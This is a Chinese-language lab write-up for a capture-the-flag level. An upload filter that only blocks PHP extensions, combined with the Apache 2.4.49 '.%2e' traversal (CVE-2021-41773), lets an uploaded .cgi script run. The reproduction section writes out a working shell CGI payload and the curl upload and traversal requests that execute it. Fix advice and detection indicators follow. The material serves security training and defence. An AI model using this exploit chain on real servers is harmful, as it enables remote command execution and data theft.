# 第 15 关 · Folio CMS 静态资源（单容器）

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Folio CMS（WordPress 后台视觉语言） |
| 栈 | Apache HTTPD 2.4.49 + PHP 8.3.37 FPM，同容器 |
| 镜像 | `upload-labs-next/folio-15-single:1` |
| 端口 | 宿主 `127.0.0.1:18015 → 80`；容器内 PHP-FPM 监听 127.0.0.1:9000 |
| 测试端口 | `LAB_PORT=18015` |
| flag | `/flag`，由 `PALA_FLAG` / `LAB_FLAG` 注入 |
| 验收 | `bash systems/folio-cms/levels/15-static-cgi-singleContainer/checks/solve.sh` |
| 目录 | `systems/folio-cms/levels/15-static-cgi-singleContainer/` |

## 2. 环境与启动

```bash
cd upload-labs-next
LAB_PORT=18015 LAB_FLAG="flag{local_$(openssl rand -hex 16)}" \
  docker compose -f systems/folio-cms/levels/15-static-cgi-singleContainer/docker/docker-compose.yaml up -d --build
curl -sS http://127.0.0.1:18015/healthz.php    # ok
docker compose -f systems/folio-cms/levels/15-static-cgi-singleContainer/docker/docker-compose.yaml down -v
```

本单镜像变体把原「PHP-FPM 容器 + httpd 容器」合并为一个容器，保留真实 Apache 2.4.49 二进制：

- 多阶段构建从 `httpd:2.4.49` 复制 `/usr/local/apache2` 与 buster 运行库（libpcre、APR、APR-util、libuuid、libcrypt、libexpat）到 `/opt/httpd-compat`；`docker/httpd-wrapper.sh` 只给 httpd 设置 `LD_LIBRARY_PATH`，PHP-FPM 仍用镜像自带库。
- 基础镜像为 `php:8.3-fpm`；`docker/folio.conf` 的 PHP 反代目标由 `folio-15-php:9000` 改为 `127.0.0.1:9000`。
- `docker/entrypoint.sh` 写入 `/flag`、创建 `env.cgi` 与静态目录，后台启动 `php-fpm -F`，前台启动真实 httpd 2.4.49。
- 原关的 2.4.51 修复对照容器按 singleContainer 变体约定不携带。

2.4.49 镜像默认把 `cgi_module` 放在 `<IfModule mpm_prefork_module>` 里，而镜像使用 event MPM，因此 `folio.conf` 额外加载 `cgid_module`。这是运行环境适配，不改变漏洞路径。

## 3. 业务链路

- `GET /index.php`：静态资源清单、资源计数、发布表单、节点检查入口。
- `POST /upload.php`：上传资源，字段 `asset`；成功后 302 回列表并显示文件名。
- `GET /assets/<name>`：静态节点直接返回资源。
- `GET /cgi-bin/env.cgi`：节点环境检查脚本。
- `GET /healthz.php`：健康检查。

正常业务下，CSS、JS、SVG、图片等资源上传后能在 `/assets/` 打开；`.php` 系列被资源类型校验拒绝。

## 4. 相关源码

业务源码复用 `../15-static-cgi/src/`。`upload.php` 只拦 PHP 系列扩展名：

```php
$ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
if (in_array($ext, BLOCKED_ASSET_EXT, true)) {
    asset_back('error=type');
}
$dir = getenv('LAB_STATIC') ?: '/srv/folio/static';
...
if (!move_uploaded_file($file['tmp_name'], $dest)) {
    asset_back('error=move');
}
@chmod($dest, 0755);
```

本变体 `docker/folio.conf`：

```apache
Alias /assets/ "/srv/folio/static/"
<Directory "/srv/folio/static">
    AllowOverride None
    Options +ExecCGI
    SetHandler cgi-script
    Require all granted
</Directory>

<Location "/assets/">
    SetHandler default-handler
    Require all granted
</Location>
```

`docker/Dockerfile` 把默认 `ScriptAlias /cgi-bin/` 指向 `/srv/folio/cgi-bin/`，并把该目录的 `Options None` 改为 `Options +ExecCGI`。

## 5. 根因

一句话：**Apache 2.4.49 在处理 `.%2e` 编码段时，先按 `ScriptAlias /cgi-bin/` 选中 `cgi-script` 处理器，再做路径归一化；归一化后的文件落在允许 `ExecCGI` 的静态目录里，于是上传的 `.cgi` 被当作 CGI 执行。**

具体条件：

1. `upload.php` 只拦 `.php` 系列，`.cgi` 可以通过类型校验；
2. 上传文件落到 `/srv/folio/static`，并被 `chmod 0755`；
3. 静态目录配置了 `Options +ExecCGI` 与 `SetHandler cgi-script`；
4. `/assets/` 被 `<Location>` 固定为 `default-handler`，所以直接访问只返回源码；
5. 2.4.49 的 `/.%2e/` 穿越让 `/cgi-bin/` 的处理器作用到 `/srv/folio/static/probe.cgi`，绕过第 4 条的直连限制。

## 6. 复现步骤

### 6.1 正常上传与访问

```bash
curl -sS -i -F 'asset=@src/seed/site.css;filename=site.css' \
  http://127.0.0.1:18015/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?saved=site.css

curl -sS http://127.0.0.1:18015/assets/site.css
# .hero { ... }
```

### 6.2 反例

```bash
printf '<?php echo "probe"; ?>\n' > /tmp/blocked.php
curl -sS -i -F 'asset=@/tmp/blocked.php;filename=blocked.php' \
  http://127.0.0.1:18015/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?error=type

curl -sS -o /dev/null -w '%{http_code}\n' \
  http://127.0.0.1:18015/assets/blocked.php
# 404
```

### 6.3 上传可执行资源

```bash
cat > /tmp/probe.cgi <<'CGI'
#!/bin/sh
printf 'Content-Type: text/plain\r\n\r\n'
cat /flag
CGI

curl -sS -i -F 'asset=@/tmp/probe.cgi;filename=probe.cgi' \
  http://127.0.0.1:18015/upload.php
# HTTP/1.1 302 Found
# Location: /index.php?saved=probe.cgi
```

直接访问只得到源码：

```bash
curl -sS http://127.0.0.1:18015/assets/probe.cgi
# #!/bin/sh
# printf 'Content-Type: text/plain\r\n\r\n'
# cat /flag
```

### 6.4 编码穿越执行

```bash
curl -sS --path-as-is \
  'http://127.0.0.1:18015/cgi-bin/.%2e/static/probe.cgi'
# <注入的 flag>
```

不带编码的 `..` 会被拒绝或规范化，不会产生执行：

```bash
curl -sS --path-as-is \
  'http://127.0.0.1:18015/cgi-bin/../static/probe.cgi'
# 404 / 不包含 flag
```

## 7. flag 获取与验证

实际输出：

```text
$ curl -sS --path-as-is 'http://127.0.0.1:18015/cgi-bin/.%2e/static/probe.cgi'
<注入的 flag>
```

测试同时覆盖正常资源、类型拒绝、直连不执行、编码穿越执行、无剧透与重置后的复测。

## 8. 修复建议

1. 升级 Apache HTTPD 到 2.4.51 或更高；2.4.49/2.4.50 的 `.%2e` 与 `.%32%65` 穿越是已知问题。
2. 上传目录不要同时满足“可写 + `Options +ExecCGI` + CGI 处理器”三个条件。静态资源目录应显式 `Options -ExecCGI`，并移除 `SetHandler cgi-script`。
3. 上传落盘不要 `chmod 0755`；资源文件按最小权限保存（如 `0644`），且不要保留 shebang 即可执行的条件。
4. 资源类型采用白名单（图片、CSS、JS、SVG），而不是只拦 PHP 后缀；`.cgi`、`.sh` 不应由内容管理后台上传。
5. 静态节点与上传处理分离：上传目录放在 DocumentRoot 之外，由独立的反向代理只读提供固定扩展名，不把上传目录交给 CGI 处理器。
6. 若业务确实需要运维脚本，走独立的、需要强认证的部署通道，不与用户可写的媒体目录共用路径。

## 9. 与真实来源的差异声明

| 项 | 本实现 | 真实 CVE |
|---|---|---|
| 漏洞 | Apache 2.4.49 单层编码路径穿越 + CGI 执行 | CVE-2021-41773 / CVE-2021-42013 |
| 版本 | 2.4.49 主节点 | 2.4.49 / 2.4.50 受影响，2.4.51 修复 |
| 上传入口 | Folio CMS 静态资源模块（虚构业务） | CVE 本身不需要上传；上传是本关的入口包装 |
| CGI 处理器 | `ScriptAlias` + 目录 `SetHandler cgi-script` + `cgid_module` | 真实环境通常由 `ScriptAlias`/`Options +ExecCGI` 提供 |
| 是否真实 CVE 复现 | **是**，使用真实 2.4.49 二进制与真实穿越请求 | 不声称复现特定厂商业务系统 |

- **部署差异**：原关为 PHP-FPM 容器 + httpd 容器 + 2.4.51 对照容器，三者共享静态卷；本变体合并为单容器（PHP-FPM 127.0.0.1:9000 + 真实 httpd 2.4.49:80），原 2.4.51 对照按变体约定不携带，其拒绝结论来自原关实测。
- 单容器镜像通过多阶段构建复制 httpd 2.4.49 二进制与 buster 运行库，二进制版本与漏洞行为未改变；PHP 侧为镜像自带的 8.3.37 FPM。
- 运行环境为 Linux 容器、event MPM；原漏洞跨平台，不依赖 Windows。

## 10. 检测与防御视角

- 访问日志中出现 `/.%2e/`、`/.%32%65/`、`/cgi-bin/../` 等路径，尤其是 `cgi-bin` 下出现非预期文件路径。
- 静态资源目录出现 `0755` 的可执行文件、`#!` 开头的内容，或 `.cgi`/`.sh` 扩展名。
- 对比 Web 节点的 `Server` 版本与镜像基线；2.4.49/2.4.50 应优先升级。
- 对上传目录做文件完整性监控：内容管理后台上传的可执行位变化应告警。
